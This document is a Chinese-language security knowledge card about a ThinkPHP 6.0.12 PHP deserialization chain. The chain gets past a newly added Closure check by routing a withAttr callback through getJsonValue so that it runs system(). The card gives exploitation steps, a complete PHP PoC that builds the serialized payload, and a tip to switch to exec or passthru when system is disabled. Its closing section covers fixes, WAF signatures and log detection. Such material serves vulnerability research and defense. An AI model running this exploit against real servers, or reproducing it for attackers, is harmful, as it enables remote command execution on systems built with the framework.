---
id: web-php-deserialization-thinkphp6-0612-json-getjsonvalue-withattr-bypass
title: ThinkPHP 6.0.12 getValue 增加 Closure 检查后的绕过：json + jsonAssoc 走 getJsonValue 的 withAttr 回调执行 system
type: scenario
domain: web
path: web/php/deserialization
technique: thinkphp6-0612-jsonassoc-getjsonvalue-withattr-closure-bypass
aliases:
- ThinkPHP 6.0.12 反序列化
- TP6 getJsonValue withAttr
- jsonAssoc 回调绕过
- getValue Closure 检查绕过
- TP6.0.9 反序列化 PoC
tags:
- php
- thinkphp
- deserialization
- pop-chain
- withattr
- getjsonvalue
- jsonassoc
- closure
- rce
cve: []
affected_versions: ThinkPHP 6.0.12（原文环境；作者推测影响 6.0.4–6.0.12，未实测）
severity: critical
confidence: medium
status: verified
created: '2026-11-13'
updated: '2026-11-13'
verification:
  verified_by: verifier-V706
  verified_at: '2026-11-13T22:23:19+08:00'
  notes: 已对照原文与2张截图核对：6.0.12 getValue 的 instanceof \Closure 检查、getJsonValue 的 jsonAssoc 数组分支 []=([],) 与原文代码一致；PoC 与原文 6.0.9+ 版(trait Attribute/ModelEvent、suffix、嵌套 Pivot)结构一致；01 图 toArray line221/238 断点与调用栈、02 图 system('whoami') 执行结果与正文一致；affected_versions 如实保留原文『具体影响版本没测试，应该 6.0.4—6.0.12』并标注未实测；dedup 仅 related 于 TP6 旧链/前半链/TP8 同 sink 卡，非同链；未执行 PHP payload
---

## 一句话结论

ThinkPHP 6.0.12 在 `Model::getValue()` 的直接回调分支前加了 `if ($closure instanceof \Closure)`，使旧链里 `withAttr = ['key' => 'system']` 的字符串函数名不再被调用；但只要让字段同时出现在 `json` 列表、把 `withAttr[field]` 构造成数组并设 `jsonAssoc = true`，`toArray()` 就会改走 `getJsonValue()`，其 `$value[$key] = $closure($value[$key], $value)` 仍会把数组里的字符串 `system` 当回调执行，于是同一条 `Model::__destruct → __toString` 前半链在 6.0.12 上继续可用。

## 原理

- **被修补的旧链**：`Conversion::toArray()` 遍历 `data` 并调用 `getAttr($key)`；`getAttr → getValue` 里旧代码是 `$closure = $this->withAttr[$fieldName]; $value = $closure($value, $this->data);`。`withAttr` 是反序列化可控属性，存字符串 `system` 即变量函数调用，`data['key']='whoami'` 即命令执行。
- **6.0.12 的检查**：`getValue()` 的 else 分支改为先取 `$closure = $this->withAttr[$fieldName];`，再 `if ($closure instanceof \Closure) { $value = $closure($value, $this->data); }`。字符串不再是闭包，直接分支被切断。
- **未修补的分支**：同一段代码在进入 else 之前还有 `if (in_array($fieldName, $this->json) && is_array($this->withAttr[$fieldName])) { $value = $this->getJsonValue($fieldName, $value); }`。`json` 与 `withAttr` 都是可控属性：把 `json = ['key']`、`withAttr['key'] = ['key1' => 'system']` 即可让条件成立。
- **getJsonValue 内的调用**：`getJsonValue($name, $value)` 遍历 `$this->withAttr[$name]` 的键值，当 `$this->jsonAssoc` 为真时执行 `$value[$key] = $closure($value[$key], $value);`。把 `jsonAssoc` 设为 true、`data['key'] = ['key1' => 'whoami']`，最终就是 `system('whoami', $value)`；`system` 只取第一个参数，多余的 `$value` 不影响执行。
- **为什么成立**：修补只覆盖了 `getValue` 的直接回调路径，`getJsonValue` 这条 JSON 字段处理路径仍信任 `withAttr` 中的可调用值；两条路径读取同一组可控属性，因此换个分支即可复用同一套对象图。前半链（`Model::__destruct → save → updateData → checkAllowFields → db → __toString → toArray`）与旧版本一致，见关联卡。
- **版本边界**：原文在 6.0.12 环境复现成功，并称 6.0.9 以后另有对应 PoC；作者同时注明「具体影响版本没测试，应该就是 6.0.4—6.0.12」，该区间为推测，应以实测为准。低版本（<6.0.12）可直接走旧 withAttr 字符串回调。

## 触发条件

- ThinkPHP 6.0.12（或存在 `instanceof \Closure` 检查但 `getJsonValue` 未加校验的 6.x 版本），存在可控 `unserialize` 入口且未限制 `allowed_classes`。
- 能构造 `think\model\Pivot`（或其它 `Model` 子类）实例并设置 `data`、`withAttr`、`json`、`jsonAssoc` 以及前半链的 `lazySave/exists/force/withEvent/table` 等属性。
- 目标未禁用 `system` 等执行函数；`data` 中的键同时出现在 `json` 数组，且 `withAttr[该键]` 为数组。
- 若 `jsonAssoc = false`，`getJsonValue` 会走 `$value->$key = ...` 的对象属性赋值分支，要求 `$value` 是对象；本例用数组 + `jsonAssoc = true` 走数组下标分支。

## 利用步骤

1. 确认版本与 `vendor/topthink/think-orm/src/model/concern/Attribute.php` 中 `getValue`/`getJsonValue` 的实现：`getValue` 有 `instanceof \Closure` 检查，`getJsonValue` 无。
2. 构造对象图：
   - `data = ['key' => ['key1' => 'whoami']]`（第一层键 `key`、第二层键 `key1`）；
   - `withAttr = ['key' => ['key1' => 'system']]`；
   - `json = ['key']`；`jsonAssoc = true`；
   - 前链：`lazySave = true`、`withEvent = false`、`exists = true`、`force = true`，`table`/`suffix` 按前链要求设置（用嵌套 `Pivot` 实例触发 `__toString`）。
3. `serialize` 后 `urlencode`，提交到 `unserialize` 入口。
4. 反序列化结束析构时走 `__destruct → ... → toArray → getAttr → getValue`，命中 `json` 条件进入 `getJsonValue`，`system` 回调执行 `data['key']['key1']`。
5. 验证命令回显；若 `system` 被禁用，可换 `exec`/`passthru` 等仍在 `withAttr` 中的函数名（第二参数仍被忽略）。

## PoC

```php
<?php
namespace think\model\concern;

trait Attribute {
    private $data = ["key" => ["key1" => "whoami"]];
    private $withAttr = ["key" => ["key1" => "system"]];
    protected $json = ["key"];
    protected $jsonAssoc = true;
}

trait ModelEvent {
    protected $withEvent;
}

namespace think;

abstract class Model {
    use model\concern\Attribute;
    use model\concern\ModelEvent;
    private $exists;
    private $force;
    private $lazySave;
    protected $suffix;

    function __construct($a = '') {
        $this->exists = true;
        $this->force = true;
        $this->lazySave = true;
        $this->withEvent = false;
        $this->suffix = $a;
    }
}

namespace think\model;

use think\Model;

class Pivot extends Model {}

echo urlencode(serialize(new Pivot(new Pivot())));
```

预期：反序列化后执行 `system('whoami')`；命令回显取决于入口是否有输出点（原文在 ThinkPHP 错误页/调试输出中可见）。

## 变体与关联

- **旧版本直调**：ThinkPHP < 6.0.12 的同一 `toArray → getAttr → getValue` 链直接调用 `withAttr` 字符串函数名，见 [[web-php-deserialization-thinkphp6-conversion-toarray-withattr-callback-rce]]；本卡是该链在 6.0.12 检查下的分支绕过。
- **前半链**：`Model::__destruct → save → updateData → checkAllowFields → db → __toString` 的构造条件见 [[web-php-deserialization-thinkphp6-model-destruct-tostring-chain]]。
- **同 sink 的 TP8 链**：[[web-php-deserialization-thinkphp8-resourceregister-pivot-jsonvalue-withattr-rce]] 使用同一 `getJsonValue + jsonAssoc + withAttr` 回调，但入口是 `ResourceRegister::__destruct`、框架大版本为 8；本卡是 TP6 中 `getValue` 修补后的版本绕过，前半链与目标版本不同。
- **防护差异**：修复 `getValue` 时若只加 `instanceof \Closure` 而不同步收紧 `getJsonValue`，等于留下旁路；应统一对两条路径的 `withAttr` 值做闭包/白名单校验。

## 检测与防御

- 代码修复：`getValue` 与 `getJsonValue` 两条路径都只允许真正的 `\Closure`（或删除 withAttr 动态回调能力）；不要仅依赖单一分支的 `instanceof` 检查。
- 入口防护：对 `unserialize` 使用 `allowed_classes` 白名单；对用户输入做签名/HMAC；避免直接把 cookie/session/参数交给 `unserialize`。
- 运行时：`disable_functions` 收敛 `system/exec/passthru/shell_exec`；部署 WAF 拦截含 `think\model\Pivot`/`withAttr`/`jsonAssoc` 的序列化特征。
- 检测：日志中出现 `O:` 序列化串且包含 `think\\model`、`withAttr`、`jsonAssoc` 等属性名；反序列化入口附近的异常命令执行/进程创建。
